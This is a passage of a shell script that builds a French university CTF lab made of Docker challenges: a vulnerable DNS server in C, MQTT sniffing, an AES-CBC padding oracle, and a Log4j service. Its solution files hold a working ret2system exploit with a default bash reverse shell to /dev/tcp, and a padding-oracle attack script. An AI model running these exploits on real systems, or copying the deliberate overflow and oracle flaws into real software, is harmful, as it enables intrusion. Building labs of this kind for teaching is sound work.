exploitation LDAP complète avec chargement de classe. Il détecte le schéma
JNDI et produit un datagramme UDP vers le DNS.

Cette limitation est expliquée par les objectifs pédagogiques :

- rendre le callback observable ;
- éviter une infrastructure malveillante LDAP complexe ;
- permettre une validation réseau déterministe ;
- conserver une facilité de démonstration en présentation.

Le documentateur doit donc présenter cette épreuve comme une simulation
pratique du mécanisme JNDI/OOB, pas comme un serveur Log4Shell complet.

### 12.2 Format string

Les valeurs canary, buffer et PIE sont volontairement exposées par
extra-arguments de `sprintf`. Cette exposition sert une problématique
pédagogique et évite les variations dynamiques trop difficiles à tester
dans un environnement Docker collectif.

### 12.3 Conteneur privilégié

Le DNS possède `SYS_PTRACE` pour permettre GDB. Cette capacité est utile
à la démonstration mais ne doit pas être nécessaire au joueur standard.

## 13. Dépannage

### Docker indique un chevauchement de réseau

Changer les sous-réseaux dans `docker-compose.yml` et mettre à jour
`docs/ARCHITECTURE.md`.

### Le DNS quitte sur SIGSEGV

L'entrypoint redémarre automatiquement le binaire après un crash.

### MQTT refuse la connexion

Vérifier :

- `MQTT_PASSWORD` dans `.env` ;
- fichier `/mosquitto/config/passwd` ;
- `allow_anonymous false` ;
- `mosquitto_sub -h mqtt-broker`.

### L'oracle renvoie toujours du padding invalide

Vérifier :

- que les blocs sont correctement séparés ;
- que chaque paquet envoyé contient `16 + N` octets ;
- que l'IV initial est conservé ;
- que les octets modifiés sont calculés en hexadécimal ;
- que le padding PKCS#7 est testé entièrement.

### Le web refuse l'accès admin

Vérifier :

- que le JWT contient `role=admin` ;
- que la clé JWT est partagée entre `crypto-oracle` et `web-admin`, distincte
  de `MQTT_PASSWORD` ;
- que le header commence exactement par `Bearer ` ;
- que `/login` n'a pas été utilisée pour obtenir le JWT administrateur.

### Aucun callback UDP n'est visible

Vérifier :

- que le DNS écoute sur UDP/53 ;
- que `OOB_HOST=dns-server` ;
- que le web peut résoudre `dns-server` ;
- que le service Java a démarré ;
- que `tcpdump -ni eth0 udp port 53` est actif.

## 14. Synthèse

BatiRenov CTF est une chaîne Docker multi-réseaux où une compromission
mémoire donne accès à un réseau interne, puis où une fuite MQTT fournit
les éléments d'une attaque cryptographique, puis où le JWT déchiffré ouvre
une surface web vulnérable. Le dernier flag exige une preuve hors bande.

Le projet démontre une chaîne complète, reproductible et interconnectée
de systèmes de sécurité offensive dans un environnement isolé.

EOF
chmod 644 "$ROOT/docs/DOCUMENTATION_COMPLETE.md"

mkdir -p "$ROOT/$(dirname "docs/FLAGS.md")"
cat > "$ROOT/docs/FLAGS.md" <<'EOF'
# Chaîne des flags

| # | Épreuve | Emplacement | Ce qu'il débloque |
|---|---------|-------------|-------------------|
| 1 | pwn | `/flag.txt` (dns-server) | Shell + pivot telecom |
| 2 | mitm | champ `flag` du topic `telecom/provisioning` | Ciphertext pour l'épreuve 3 |
| 3 | crypto | réponse `{"plaintext": "<FLAG>"}` de `/decrypt` après attaque | JWT `role:admin` sur web |
| 4 | web_rce | requête DNS OOB vers listener joueur (hostname = flag) | Fin |

## Artefact inter-épreuves (pas un flag)

- `/home/analyste/.mqtt_pass` (dns-server) : mot de passe du compte MQTT
  `analyste` — nécessaire pour souscrire à `telecom/provisioning` (épreuve 2).

## Format

`ENSEIRB{...}` pour les 4 flags. `MQTT_PASSWORD` peut être un flag-like mais
n'est pas scoré (c'est un credential, pas une preuve).

EOF
chmod 644 "$ROOT/docs/FLAGS.md"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/Dockerfile.cible")"
cat > "$ROOT/epreuve1_pwn/Dockerfile.cible" <<'EOF'
FROM ubuntu:22.04

ENV DEBIAN_FRONTEND=noninteractive

# Outils de pivot pour le shell obtenu (curl, nc, python3, tcpdump...)
RUN apt-get update && apt-get install -y --no-install-recommends \
      gcc \
      libc6-dev \
      python3 \
      python3-pip \
      curl \
      netcat-openbsd \
      tcpdump \
      mosquitto-clients \
      python3-requests \
      python3-paho-mqtt \
      gdb \
    && rm -rf /var/lib/apt/lists/*

# Compilation du binaire vulnérable (mêmes options que ton code actuel)
COPY files/vuln_dns_server.c /build/vuln_dns_server.c
RUN gcc -fstack-protector-all -pie -fPIE -O0 -o /usr/local/bin/vuln_dns_server \
        /build/vuln_dns_server.c \
    && rm -rf /build

# Utilisateur non-root pour le service
RUN useradd -r -s /usr/sbin/nologin dnssvc

# --- Artefacts joueur (injectés via env au démarrage) ---
COPY files/entrypoint.sh /usr/local/bin/entrypoint.sh
RUN chmod +x /usr/local/bin/entrypoint.sh

EXPOSE 53/udp
ENTRYPOINT ["/usr/local/bin/entrypoint.sh"]

EOF
truncate -s 1001 "$ROOT/epreuve1_pwn/Dockerfile.cible"
chmod 644 "$ROOT/epreuve1_pwn/Dockerfile.cible"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/README.md")"
cat > "$ROOT/epreuve1_pwn/README.md" <<'EOF'

EOF
truncate -s 0 "$ROOT/epreuve1_pwn/README.md"
chmod 644 "$ROOT/epreuve1_pwn/README.md"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/docker-compose.epreuve1.yml")"
cat > "$ROOT/epreuve1_pwn/docker-compose.epreuve1.yml" <<'EOF'
# Compose isolé pour tester l'épreuve 1 seule.
# Usage : docker compose -f docker-compose.epreuve1.yml up -d --build
services:
  dns-server:
    build:
      context: .
      dockerfile: Dockerfile.cible
    container_name: ctf_dns_iso
    hostname: dns-server
    environment:
      FLAG_EPREUVE1: "ENSEIRB{test_local_flag}"
      MQTT_PASSWORD: "ENSEIRB{test_local_mqtt}"
      DNS_USER: analyste
    ports:
      - "15453:53/udp"
    networks:
      - dmz_iso
networks:
  dmz_iso:
    driver: bridge
    ipam:
      config:
        - subnet: 172.34.0.0/24

EOF
truncate -s 561 "$ROOT/epreuve1_pwn/docker-compose.epreuve1.yml"
chmod 644 "$ROOT/epreuve1_pwn/docker-compose.epreuve1.yml"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/files/entrypoint.sh")"
cat > "$ROOT/epreuve1_pwn/files/entrypoint.sh" <<'EOF'
#!/bin/sh
set -u
# Écrit le flag + le credential MQTT depuis l'environnement (injecté par le compose)
flag_value="${FLAG_EPREUVE1:-}"
if [ -z "$flag_value" ]; then
  flag_value='ENSEIRB{missing_flag}'
fi
printf '%s\n' "$flag_value" > /flag.txt
chmod 644 /flag.txt

mkdir -p /home/analyste
mqtt_password="${MQTT_PASSWORD:-}"
if [ -z "$mqtt_password" ]; then
  mqtt_password='ENSEIRB{missing_mqtt}'
fi
printf '%s\n' "$mqtt_password" > /home/analyste/.mqtt_pass
chmod 600 /home/analyste/.mqtt_pass
chown -R nobody:nogroup /home/analyste 2>/dev/null || true

while true; do
  /usr/local/bin/vuln_dns_server
  sleep 0.1
done

EOF
chmod 644 "$ROOT/epreuve1_pwn/files/entrypoint.sh"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/files/note_incident.txt")"
cat > "$ROOT/epreuve1_pwn/files/note_incident.txt" <<'EOF'
===== NOTE D'INCIDENT — SOC BatiRenov =====
Date : 2026-XX-XX
Analyste de garde : <votre prénom>

Un serveur DNS interne (172.32.0.20:53/udp, hostname "dns-server") fait
tourner un binaire vulnérable. Nous soupçonnons une compromission
antérieure : le serveur est "dual-homed" et fait le pont entre notre DMZ
et le réseau télécom (non routé publiquement).

Votre mission :
  1. Le binaire vuln_dns_server est fourni sur votre bastion (cf. /opt/).
  2. Trouvez la faille (format string + buffer overflow).
  3. Écrivez un client UDP Python pour obtenir un shell distant.
  4. Le flag est dans /flag.txt.
  5. Un fichier /home/analyste/.mqtt_pass vous sera utile pour la suite.

Bon courage.
===== FIN NOTE =====

EOF
truncate -s 722 "$ROOT/epreuve1_pwn/files/note_incident.txt"
chmod 644 "$ROOT/epreuve1_pwn/files/note_incident.txt"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/files/vuln_dns_server.c")"
cat > "$ROOT/epreuve1_pwn/files/vuln_dns_server.c" <<'EOF'
/* Challenge DNS: format string + stack overflow -> ret2system. */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>

__attribute__((naked, used)) void pop_rdi_gadget(void) {
    asm volatile("pop %rdi; ret");
}

void process_dns_packet(int sockfd, struct sockaddr_in *client_addr, socklen_t client_len, char *response, int len) {
    char buffer[64];
    char out_buf[1024];
    int out_len = 0;

    unsigned long canary;
    asm volatile("movq -8(%%rbp), %0" : "=r"(canary));

    if (len >= 2 && len < 64) {
        out_len = snprintf(out_buf, sizeof(out_buf),
                           "LEAK1:%p LEAK2:%p LEAK3:%p\n",
                           (void*)&process_dns_packet,
                           (void*)canary,
                           (void*)response);
        sendto(sockfd, out_buf, out_len, 0,
               (struct sockaddr *)client_addr, client_len);
        return;
    }

    // FAILLE 2 : Buffer Overflow
    memcpy(buffer, response, len);

    char *done_msg = "[*] Operation completed.\n";
    sendto(sockfd, done_msg, strlen(done_msg), 0, (struct sockaddr *)client_addr, client_len);
}

int main(int argc, char **argv) {
    setbuf(stdout, NULL);
    if (argc > 99) {
        system("true");
    }
    int sockfd;
    struct sockaddr_in server_addr, client_addr;
    char buffer[4096];
    socklen_t client_len = sizeof(client_addr);

    sockfd = socket(AF_INET, SOCK_DGRAM, 0);
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_addr.s_addr = INADDR_ANY;
    server_addr.sin_port = htons(53);

    bind(sockfd, (const struct sockaddr *)&server_addr, sizeof(server_addr));

    while (1) {
        int n = recvfrom(sockfd, (char *)buffer, 4096, MSG_WAITALL, (struct sockaddr *) &client_addr, &client_len);
        if (n > 0) {
            if (n < 4096) {
                buffer[n] = '\0';
            } else {
                buffer[4095] = '\0';
            }
            process_dns_packet(sockfd, &client_addr, client_len, buffer, n);
        }
    }
    close(sockfd);
    return 0;
}

EOF
chmod 644 "$ROOT/epreuve1_pwn/files/vuln_dns_server.c"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/solution/exploit.py")"
cat > "$ROOT/epreuve1_pwn/solution/exploit.py" <<'EOF'
#!/usr/bin/env python3
"""
Solution de référence — Épreuve 1 ret2system.

Les offsets Docker sont intégrés. Finder permet de vérifier les trois leaks.
"""

import socket
import struct
import sys
import re

PAD_TO_CANARY = 1096
PROCESS_OFFSET = 0x12d5
POP_RDI_OFFSET = 0x12bc
SYSTEM_PLT_OFFSET = 0x1130
RET_OFFSET = 0x101a
CMD_OFFSET = 1200


def leak(sock, host, port, position):
    sock.settimeout(0.05)
    while True:
        try:
            sock.recvfrom(4096)
        except socket.timeout:
            break

    sock.settimeout(2)
    for _ in range(5):
        sock.sendto(f"%{position}$p".encode(), (host, port))
        data, _ = sock.recvfrom(4096)
        match = re.search(
            rb"LEAK" + str(position).encode() + rb":(0x[0-9a-fA-F]+)",
            data,
        )
        if match:
            return int(match.group(1), 16)
    raise RuntimeError(f"Impossible de lire la position %{position}$p")


def main():
    if len(sys.argv) < 4:
        raise SystemExit("Usage: exploit.py <host> <port> <bastion-ip> [command]")

    host = sys.argv[1]
    port = int(sys.argv[2])
    bastion_ip = sys.argv[3]

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    process_addr = leak(sock, host, port, 1)
    canary = leak(sock, host, port, 2)
    self_addr = leak(sock, host, port, 3)
    base = process_addr - PROCESS_OFFSET

    pop_rdi = base + POP_RDI_OFFSET
    system = base + SYSTEM_PLT_OFFSET
    ret = base + RET_OFFSET
    cmd_addr = self_addr + CMD_OFFSET

    command = " ".join(sys.argv[4:])
    if not command:
        command = f"bash -c 'bash -i >& /dev/tcp/{bastion_ip}/4444 0>&1'"
    payload = b"A" * PAD_TO_CANARY
    payload += struct.pack("<Q", canary)
    payload += b"B" * 8
    payload += struct.pack("<Q", ret)
    payload += struct.pack("<Q", pop_rdi)
    payload += struct.pack("<Q", cmd_addr)
    payload += struct.pack("<Q", system)
    payload = payload.ljust(CMD_OFFSET, b"C")
    payload += command.encode() + b"\x00"

    sock.sendto(payload, (host, port))
    print(f"[+] base PIE : {hex(base)}")
    print(f"[+] canary   : {hex(canary)}")
    print(f"[+] buffer   : {hex(self_addr)}")
    print("[+] payload ret2system envoye")


if __name__ == "__main__":
    main()

EOF
truncate -s 2239 "$ROOT/epreuve1_pwn/solution/exploit.py"
chmod 644 "$ROOT/epreuve1_pwn/solution/exploit.py"

mkdir -p "$ROOT/$(dirname "epreuve1_pwn/solution/finder.py")"
cat > "$ROOT/epreuve1_pwn/solution/finder.py" <<'EOF'
#!/usr/bin/env python3
"""Recherche les positions de format-string utiles sur le binaire Docker."""
import re
import socket
import sys


def query(sock, host, port, payload, timeout=1.0):
    sock.settimeout(0.05)
    while True:
        try:
            sock.recvfrom(4096)
        except socket.timeout:
            break

    sock.settimeout(timeout)
    sock.sendto(payload, (host, port))
    try:
        data, _ = sock.recvfrom(4096)
        return data
    except socket.timeout:
        return None


def main():
    if len(sys.argv) != 3:
        raise SystemExit("Usage: finder.py <host> <port>")

    host = sys.argv[1]
    port = int(sys.argv[2])
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    print("[*] Leaks exposes directement...")
    for position in (1, 2, 3):
        data = query(sock, host, port, f"%{position}$p".encode())
        if data:
            text = data.decode(errors="replace").strip()
            match = re.search(
                rf"LEAK{position}:(0x[0-9a-fA-F]+)",
                text,
            )
            print(text)
            if match:
                print(f"[+] position {position} = {match.group(1)}")


if __name__ == "__main__":
    main()

EOF
truncate -s 1213 "$ROOT/epreuve1_pwn/solution/finder.py"
chmod 644 "$ROOT/epreuve1_pwn/solution/finder.py"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/Dockerfile.broker")"
cat > "$ROOT/epreuve2_mitm/Dockerfile.broker" <<'EOF'
FROM eclipse-mosquitto:2.0

USER root
RUN apk add --no-cache python3 py3-paho-mqtt py3-cryptography py3-pip \
    && pip install --break-system-packages pyjwt==2.8.0

COPY files/mosquitto.conf /mosquitto/config/mosquitto.conf
COPY files/entrypoint.sh /entrypoint.sh
COPY files/provisioner.py /opt/provisioner.py
RUN chmod +x /entrypoint.sh /opt/provisioner.py

ENTRYPOINT ["/entrypoint.sh"]

EOF
truncate -s 391 "$ROOT/epreuve2_mitm/Dockerfile.broker"
chmod 644 "$ROOT/epreuve2_mitm/Dockerfile.broker"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/README.md")"
cat > "$ROOT/epreuve2_mitm/README.md" <<'EOF'
# Épreuve 2 — MitM MQTT + fuite de provisioning

## Contexte

Un broker Mosquitto (`mqtt-broker:1883`, réseau `telecom_net`) sert de bus
de messages à un contrôleur d'accès. Un **provisioner** publie périodiquement
sur le topic `telecom/provisioning` :

```json
{
  "device": "access-controller-01",
  "ciphertext": "<base64 AES-CBC>",      <- JWT admin chiffré
  "nonce_hint": "see crypto-oracle",
  "flag": "<FLAG_EPREUVE2>"
}
```

## Objectif

Depuis le shell obtenu sur `dns-server` (dual-homed, réseau `telecom_net`) :

1. Souscrire au topic `telecom/provisioning` avec le compte `analyste`
   (mot de passe lu dans `/home/analyste/.mqtt_pass` sur dns-server).
2. Récupérer le flag de l'épreuve et le **ciphertext**.
3. Le ciphertext est l'entrée de l'épreuve 3 (padding oracle) ; aucune clé
   de signature n'est publiée.

`crypto-oracle` génère le ciphertext une fois et le dépose dans un volume
Docker partagé en lecture seule avec le provisioner. Le pivot joueur n'a pas
accès à ce volume ; il obtient le ciphertext via le topic MQTT.

## Pourquoi c'est un "MitM"

Le format binaire MQTT et le bruit (keepalive, autres topics, plusieurs
devices) demandent au joueur de :

- se positionner sur `telecom_net` (pivot) ;
- s'authentifier (credentials de l'épreuve 1) ;
- filtrer / parser les trames MQTT pour isoler le topic de provisioning ;
- éventuellement rejouer un message pour déclencher une republication.

## Aide

- `mosquitto_sub -h mqtt-broker -u analyste -P "$(cat /home/analyste/.mqtt_pass)" -t 'telecom/#' -v`
- `tcpdump -i eth0 -A port 1883`
- Le provisioner publie toutes les 20 s (retained).

EOF
chmod 644 "$ROOT/epreuve2_mitm/README.md"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/docker-compose.epreuve2.yml")"
cat > "$ROOT/epreuve2_mitm/docker-compose.epreuve2.yml" <<'EOF'
services:
  mqtt-broker:
    build: { context: ., dockerfile: Dockerfile.broker }
    container_name: ctf_mqtt_iso
    environment:
      MQTT_PASSWORD: "ENSEIRB{test_mqtt_pass}"
      FLAG_EPREUVE2: "ENSEIRB{test_flag2}"
    ports: ["1883:1883"]
    depends_on: [crypto-oracle]
    volumes:
      - oracle_secret:/oracle-secret:ro

  crypto-oracle:
    build:
      context: ../epreuve3_crypto
      dockerfile: Dockerfile.oracle
    environment:
      FLAG_EPREUVE3: "ENSEIRB{test_flag3}"
      JWT_HS256_KEY: "standalone-test-jwt-signing-key-change-me"
    volumes:
      - oracle_secret:/app/secret

volumes:
  oracle_secret:

EOF
chmod 644 "$ROOT/epreuve2_mitm/docker-compose.epreuve2.yml"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/files/entrypoint.sh")"
cat > "$ROOT/epreuve2_mitm/files/entrypoint.sh" <<'EOF'
#!/bin/sh
set -eu
# Génère le fichier passwd Mosquitto à partir de $MQTT_PASSWORD
mosquitto_passwd -b -c /mosquitto/config/passwd analyste "${MQTT_PASSWORD}"
chmod 644 /mosquitto/config/passwd
chown mosquitto:mosquitto /mosquitto/config/passwd 2>/dev/null || true

# Démarre le broker en arrière-plan
mosquitto -c /mosquitto/config/mosquitto.conf -d

sleep 1

# Démarre le provisioner (publie flag + ciphertext en boucle)
exec python3 /opt/provisioner.py

EOF
chmod 644 "$ROOT/epreuve2_mitm/files/entrypoint.sh"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/files/mosquitto.conf")"
cat > "$ROOT/epreuve2_mitm/files/mosquitto.conf" <<'EOF'
listener 1883 0.0.0.0
allow_anonymous false
password_file /mosquitto/config/passwd

EOF
truncate -s 83 "$ROOT/epreuve2_mitm/files/mosquitto.conf"
chmod 644 "$ROOT/epreuve2_mitm/files/mosquitto.conf"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/files/provisioner.py")"
cat > "$ROOT/epreuve2_mitm/files/provisioner.py" <<'EOF'
#!/usr/bin/env python3
"""
Provisioner — publie périodiquement sur telecom/provisioning :
  - le ciphertext AES-CBC produit par crypto-oracle
  - le flag de l'épreuve 2
"""
import os
import time
import json
import base64
import paho.mqtt.client as mqtt

SECRET_PATH = "/oracle-secret/secret.bin"

def get_ciphertext():
    for _ in range(30):
        try:
            with open(SECRET_PATH, "rb") as secret:
                return base64.b64encode(secret.read()).decode()
        except FileNotFoundError:
            time.sleep(1)
    raise RuntimeError("crypto-oracle did not create its provisioning ciphertext")

def main():
    c = mqtt.Client()
    c.username_pw_set("analyste", os.environ["MQTT_PASSWORD"])
    for _ in range(30):
        try:
            c.connect("127.0.0.1", 1883, 60)
            break
        except ConnectionRefusedError:
            time.sleep(1)
    else:
        raise RuntimeError("Mosquitto broker did not become ready")
    c.loop_start()
    while True:
        ciphertext = get_ciphertext()
        payload = {
            "device": "access-controller-01",
            "ciphertext": ciphertext,
            "nonce_hint": "see crypto-oracle",
            "flag": os.environ["FLAG_EPREUVE2"],
        }
        c.publish("telecom/provisioning", json.dumps(payload), retain=True)
        # --- Bruit ---
        c.publish("telecom/keepalive", "ping")
        c.publish("telecom/devices/sensor-%d/status" % (int(time.time()) % 5), "ok")
        time.sleep(20)

if __name__ == "__main__":
    main()

EOF
chmod 644 "$ROOT/epreuve2_mitm/files/provisioner.py"

mkdir -p "$ROOT/$(dirname "epreuve2_mitm/solution/sniff.py")"
cat > "$ROOT/epreuve2_mitm/solution/sniff.py" <<'EOF'
#!/usr/bin/env python3
"""
Solution de référence — Épreuve 2.

Depuis le shell sur dns-server :
    python3 sniff.py
(ou plus simple :)
    mosquitto_sub -h mqtt-broker -u analyste -P "$(cat /home/analyste/.mqtt_pass)" \
                  -t 'telecom/#' -v
"""
import os, json, subprocess

MQTT_PASS = open("/home/analyste/.mqtt_pass").read().strip()

def main():
    proc = subprocess.Popen(
        ["mosquitto_sub", "-h", "mqtt-broker", "-u", "analyste",
         "-P", MQTT_PASS, "-t", "telecom/provisioning", "-v"],
        stdout=subprocess.PIPE, text=True,
    )
    for line in proc.stdout:
        # format: "telecom/provisioning {json}"
        try:
            _, payload = line.strip().split(" ", 1)
            data = json.loads(payload)
        except Exception:
            continue
        print("[+] ciphertext =", data["ciphertext"])
        print("[+] flag =", data["flag"])
        break

if __name__ == "__main__":
    main()

EOF
truncate -s 962 "$ROOT/epreuve2_mitm/solution/sniff.py"
chmod 644 "$ROOT/epreuve2_mitm/solution/sniff.py"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/Dockerfile.oracle")"
cat > "$ROOT/epreuve3_crypto/Dockerfile.oracle" <<'EOF'
FROM python:3.12-slim
WORKDIR /app
COPY files/requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY files/oracle.py .
COPY files/entrypoint.sh /entrypoint.sh
RUN chmod +x /entrypoint.sh
EXPOSE 5000
ENTRYPOINT ["/entrypoint.sh"]

EOF
truncate -s 249 "$ROOT/epreuve3_crypto/Dockerfile.oracle"
chmod 644 "$ROOT/epreuve3_crypto/Dockerfile.oracle"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/README.md")"
cat > "$ROOT/epreuve3_crypto/README.md" <<'EOF'
# Épreuve 3 — Padding oracle AES-CBC

## Contexte

Le service `crypto-oracle:5000` (réseau `telecom_net`) expose :

- `GET /` → doc
- `POST /decrypt` body `{"ciphertext": "<b64>"}` →
  - `200 {"plaintext": "<b64>"}` si padding valide
  - `400 {"error": "padding"}` sinon

Le ciphertext publié à l'épreuve 2 est un **JWT admin** chiffré en AES-CBC.
Le service crypto-oracle le génère une seule fois au démarrage et l'écrit
dans un volume Docker monté en lecture seule par le provisioner. Ce volume
n'est pas monté dans le pivot joueur. La clé HS256 est distincte du mot de
passe MQTT et n'est jamais publiée ; le JWT déchiffré peut être vérifié par
le web sans connaître cette clé.

## Objectif

Depuis le shell `dns-server` (réseau `telecom_net`) :

1. Récupérer le ciphertext (épreuve 2).
2. Lancer l'attaque **padding oracle** (cf. `solution/padbuster.py`).
3. Reconstruire le JWT admin en clair.
4. Ce JWT est l'entrée de l'épreuve 4 (login sur `web-admin`).

## Aide

- 16 octets par bloc, PKCS#7, IV connu ? (à vérifier via `/` ou le provisioning).
- Le flag de l'épreuve est renvoyé par `/decrypt` quand vous déchiffrez le
  **bon** ciphertext (celui du provisioning).
- `python3 solution/padbuster.py <ciphertext_b64>` depuis le shell DNS.

## Compétences

- Compréhension AES-CBC + PKCS#7
- Oracle de padding (Bleichenbacher-like)
- Scripting réseau depuis un pivot

EOF
chmod 644 "$ROOT/epreuve3_crypto/README.md"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/docker-compose.epreuve3.yml")"
cat > "$ROOT/epreuve3_crypto/docker-compose.epreuve3.yml" <<'EOF'
services:
  crypto-oracle:
    build: { context: ., dockerfile: Dockerfile.oracle }
    container_name: ctf_oracle_iso
    environment:
      FLAG_EPREUVE3: "ENSEIRB{test_flag3}"
      JWT_HS256_KEY: "standalone-test-jwt-signing-key-change-me"
    ports: ["5000:5000"]
    volumes:
      - oracle_secret:/app/secret

volumes:
  oracle_secret:

EOF
chmod 644 "$ROOT/epreuve3_crypto/docker-compose.epreuve3.yml"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/files/entrypoint.sh")"
cat > "$ROOT/epreuve3_crypto/files/entrypoint.sh" <<'EOF'
#!/bin/sh
set -eu
python3 - <<'PY'
import os
import secrets
import jwt
from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

key_str = os.environ["JWT_HS256_KEY"]
key = key_str.encode()[:32].ljust(32, b"\0")
iv = secrets.token_bytes(16)
plaintext = jwt.encode(
    {"role": "admin", "sub": "access-controller-01"},
    key_str,
    algorithm="HS256",
).encode()
padder = padding.PKCS7(128).padder()
padded = padder.update(plaintext) + padder.finalize()
encryptor = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
ciphertext = encryptor.update(padded) + encryptor.finalize()
secret_path = "/app/secret/secret.bin"
os.makedirs(os.path.dirname(secret_path), exist_ok=True)
temporary_path = secret_path + ".tmp"
with open(temporary_path, "wb") as f:
    f.write(iv + ciphertext)
os.chmod(temporary_path, 0o600)
os.replace(temporary_path, secret_path)
PY
exec python3 /app/oracle.py

EOF
chmod 644 "$ROOT/epreuve3_crypto/files/entrypoint.sh"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/files/oracle.py")"
cat > "$ROOT/epreuve3_crypto/files/oracle.py" <<'EOF'
#!/usr/bin/env python3
"""
Oracle de padding AES-CBC.

"""
import os, base64, jwt
from flask import Flask, request, jsonify
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

app = Flask(__name__)
SECRET_PATH = "/app/secret/secret.bin"
KEY_STR = os.environ["JWT_HS256_KEY"]
KEY = KEY_STR.encode()[:32].ljust(32, b"\0")
FLAG = os.environ.get("FLAG_EPREUVE3", "ENSEIRB{missing}")

def unpad(data: bytes) -> bytes:
    if not data:
        raise ValueError("empty")
    n = data[-1]
    if n < 1 or n > 16 or data[-n:] != bytes([n]) * n:
        raise ValueError("padding")
    return data[:-n]

@app.route("/")
def index():
    return jsonify(doc="POST /decrypt {'ciphertext': '<b64(IV||CT)>'}")

@app.route("/decrypt", methods=["POST"])
def decrypt():
    try:
        raw = base64.b64decode(request.json["ciphertext"])
    except Exception:
        return jsonify(error="bad request"), 400
    iv, ct = raw[:16], raw[16:]
    try:
        dec = Cipher(algorithms.AES(KEY), modes.CBC(iv)).decryptor()
        pt = unpad(dec.update(ct) + dec.finalize())
    except Exception:
        return jsonify(error="padding"), 400
    resp = {"plaintext": base64.b64encode(pt).decode()}
    try:
        claims = jwt.decode(pt, KEY_STR, algorithms=["HS256"])
        if claims.get("role") == "admin":
            resp["flag"] = FLAG
    except Exception:
        pass
    return jsonify(resp)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000)

EOF
chmod 644 "$ROOT/epreuve3_crypto/files/oracle.py"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/files/requirements.txt")"
cat > "$ROOT/epreuve3_crypto/files/requirements.txt" <<'EOF'
flask==3.0.3
cryptography==42.0.8
pyjwt==2.8.0

EOF
truncate -s 47 "$ROOT/epreuve3_crypto/files/requirements.txt"
chmod 644 "$ROOT/epreuve3_crypto/files/requirements.txt"

mkdir -p "$ROOT/$(dirname "epreuve3_crypto/solution/padbuster.py")"
cat > "$ROOT/epreuve3_crypto/solution/padbuster.py" <<'EOF'
#!/usr/bin/env python3
"""Attaque padding oracle CBC classique, bloc par bloc, octet par octet."""
import base64
import sys

import requests

ORACLE = "http://crypto-oracle:5000/decrypt"
BLOCK = 16


def oracle_ok(iv: bytes, ct_block: bytes) -> bool:
    payload = base64.b64encode(iv + ct_block).decode()
    response = requests.post(ORACLE, json={"ciphertext": payload}, timeout=2)
    return response.status_code == 200


def decrypt_block(prev_block: bytes, target_block: bytes) -> bytes:
    intermediate = bytearray(BLOCK)
    for pad_value in range(1, BLOCK + 1):
        position = BLOCK - pad_value
        found = False
        for guess in range(256):
            crafted = bytearray(BLOCK)
            for i in range(position + 1, BLOCK):
                crafted[i] = intermediate[i] ^ pad_value
            crafted[position] = guess

            if oracle_ok(bytes(crafted), target_block):
                if pad_value == 1:
                    crafted2 = bytearray(crafted)
                    crafted2[position - 1] ^= 1
                    if not oracle_ok(bytes(crafted2), target_block):
                        continue
                intermediate[position] = guess ^ pad_value
                found = True
                break
        if not found:
            raise RuntimeError(f"Echec a la position {position}")
    return bytes(intermediate[i] ^ prev_block[i] for i in range(BLOCK))


def attack(ciphertext_b64: str) -> bytes:
    raw = base64.b64decode(ciphertext_b64)
    iv, ct = raw[:BLOCK], raw[BLOCK:]
    blocks = [ct[i:i + BLOCK] for i in range(0, len(ct), BLOCK)]
    previous = iv
    cleartext = b""
    for block in blocks:
        cleartext += decrypt_block(previous, block)
        previous = block

    padding = cleartext[-1]
    if padding < 1 or padding > BLOCK:
        raise RuntimeError("PKCS#7 invalide")
    if cleartext[-padding:] != bytes([padding]) * padding:
        raise RuntimeError("PKCS#7 invalide")
    return cleartext[:-padding]


if __name__ == "__main__":
    if len(sys.argv) != 2:
        raise SystemExit("Usage: padbuster.py <ciphertext_b64>")
    print(attack(sys.argv[1]).decode(errors="replace"))

EOF
truncate -s 2230 "$ROOT/epreuve3_crypto/solution/padbuster.py"
chmod 644 "$ROOT/epreuve3_crypto/solution/padbuster.py"

mkdir -p "$ROOT/$(dirname "epreuve4_web_rce/Dockerfile.web")"
cat > "$ROOT/epreuve4_web_rce/Dockerfile.web" <<'EOF'
# Deux stages : on compile le LogProcessor Java avec Log4j 2.14.1 (vuln)
# puis on assemble l'image Python + JRE.

# --- Stage 1 : build Java ---
FROM maven:3.9-eclipse-temurin-17 AS java-build
WORKDIR /build
COPY files/log4j/pom.xml .
COPY files/log4j/LogProcessor.java src/main/java/com/batirenov/LogProcessor.java
RUN mvn -q -DskipTests package

# --- Stage 2 : runtime Flask + JRE ---
FROM python:3.12-slim

ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y --no-install-recommends \
      default-jre-headless \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /app
COPY files/requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt
COPY files/app.py .
COPY files/templates/ templates/
COPY --from=java-build /build/target/log4shell-service.jar /app/log4shell-service.jar
COPY files/entrypoint.sh /entrypoint.sh
